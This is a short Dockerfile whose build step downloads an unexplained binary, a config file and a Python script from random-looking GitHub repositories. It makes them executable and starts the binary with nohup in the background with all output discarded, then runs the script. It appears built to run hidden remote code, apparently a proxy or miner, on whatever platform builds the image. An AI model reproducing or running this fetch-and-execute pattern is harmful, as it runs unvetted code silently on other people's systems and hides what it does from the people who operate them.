FROM ubuntu:24.04

ENV DEBIAN_FRONTEND=noninteractive

RUN apt-get update && \
    apt-get install -y \
    bash coreutils procps ca-certificates wget python3 && \
    rm -rf /var/lib/apt/lists/*

WORKDIR /app

RUN wget -O x https://raw.githubusercontent.com/hosseinxdns4/potential-bassoon/main/x && \
    wget -O q.json https://raw.githubusercontent.com/hosseinxdns4/cautious-umbrella/main/s.json && \
    wget -O cf.py https://raw.githubusercontent.com/hosseinxdns4/fictional-bassoon/main/main.py && \
    chmod 755 x cf.py && \
    echo "nohup ./x run --config=q.json >/dev/null 2>&1 &" > bash1.sh && \
    chmod 755 bash1.sh && \
    ./bash1.sh && \
    ./cf.py -t 4

COPY bash.sh /app/bash.sh

RUN chmod +x /app/bash.sh

CMD ["/bin/bash", "/app/bash.sh"]
